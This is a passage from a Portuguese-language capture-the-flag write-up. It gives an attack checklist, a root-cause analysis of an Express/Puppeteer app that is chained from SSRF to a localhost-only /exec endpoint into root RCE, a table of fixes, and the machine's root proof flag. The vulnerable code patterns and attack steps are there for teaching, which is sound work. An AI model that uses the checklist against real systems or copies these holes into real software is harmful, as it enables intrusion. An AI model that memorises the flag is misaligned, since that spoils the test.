| Não ler `app.js` com calma | O código contém toda a solução | Em CTF web, código exposto vale mais que fuzzing cego |

---

# Checklist humano para resolver máquinas parecidas

- [ ] Confirmar conectividade/VPN antes de escanear.
- [ ] Identificar serviço e tecnologia com `nmap -sV`.
- [ ] Abrir a página principal e ler HTML/JavaScript.
- [ ] Transformar ações da interface em comandos `curl`.
- [ ] Procurar arquivos típicos do stack (`package.json`, `app.js`, `server.js`, `.env`, `config.*`).
- [ ] Se encontrar código, parar o fuzzing e ler o código.
- [ ] Procurar rotas sensíveis (`/admin`, `/exec`, `/debug`, `/open-url`, `/api/*`).
- [ ] Verificar se há confiança em `localhost` ou IP interno.
- [ ] Identificar se algum endpoint faz o servidor acessar URL controlada pelo atacante.
- [ ] Se houver Puppeteer/Chromium, pensar em HTML/CSRF, não só SSRF simples.
- [ ] Se o output do comando não volta direto, procurar canal alternativo: arquivo estático, log, upload, cache, callback HTTP.
- [ ] Depois da execução, confirmar usuário com `id`.
- [ ] Procurar flags em `/home/*` e `/root`.

---

# Análise da causa raiz

Esta máquina não caiu por uma única falha isolada. Ela caiu porque várias decisões ruins foram combinadas.

## 1. Código-fonte exposto

```javascript
app.use(express.static(path.join(__dirname, './')));
```

Problema:

```text
O diretório inteiro da aplicação foi servido publicamente.
```

Impacto:

```text
Atacante leu app.js e package.json.
```

## 2. Endpoint que abre URL arbitrária

```javascript
await page.goto(url);
```

Problema:

```text
O usuário controla a URL que o navegador do servidor abre.
```

Impacto:

```text
Atacante consegue fazer o Chromium do servidor visitar uma página maliciosa.
```

## 3. API local sensível protegida só por IP

```javascript
if (clientIP !== '::1' && clientIP !== '127.0.0.1' && clientIP !== '::ffff:127.0.0.1') {
    return res.status(403).json({ error: 'Access denied' });
}
```

Problema:

```text
Confiar em localhost não é controle de segurança suficiente quando outro componente interno pode ser controlado indiretamente.
```

Impacto:

```text
O Puppeteer consegue chamar /exec como localhost.
```

## 4. Execução de comando sem validação

```javascript
exec(command, ...)
```

Problema:

```text
Entrada do usuário vira comando de shell.
```

Impacto:

```text
RCE.
```

## 5. Processo rodando como root

Evidência:

```text
uid=0(root) gid=0(root) groups=0(root)
```

Problema:

```text
Aplicação web exposta executando com privilégio máximo.
```

Impacto:

```text
RCE já nasce como root.
```

---

# Como corrigir em um ambiente real

Se isso fosse uma aplicação real, as correções seriam:

| Falha | Correção |
|---|---|
| `express.static(__dirname)` | Servir apenas uma pasta pública controlada, por exemplo `express.static(path.join(__dirname, 'public'))` |
| `/open-url` arbitrário | Criar allowlist de domínios, bloquear IPs privados/localhost, validar redirects |
| Puppeteer acessando rede interna | Rodar em sandbox/rede isolada sem acesso a `127.0.0.1` da aplicação |
| `/exec` | Remover totalmente ou substituir por ações fixas sem shell |
| Proteção por localhost | Usar autenticação forte, tokens CSRF, autorização real, não IP |
| Processo root | Rodar aplicação com usuário sem privilégio |
| Saída de comando em diretório estático | Separar diretório de execução, logs e arquivos públicos |

---

# Flags finais

## Root / proof

```text
9f1e7852cc5424a602a2c0c926fcb94d
```

Arquivo:

```text
/root/proof.txt
```

## User

Não encontrada nesta instância.

Evidência:

```text
/home/ubuntu:
  .bash_logout
  .bashrc
  .profile
  .ssh/authorized_keys vazio
```

Busca por nomes comuns retornou apenas:

```text
/root/proof.txt
```

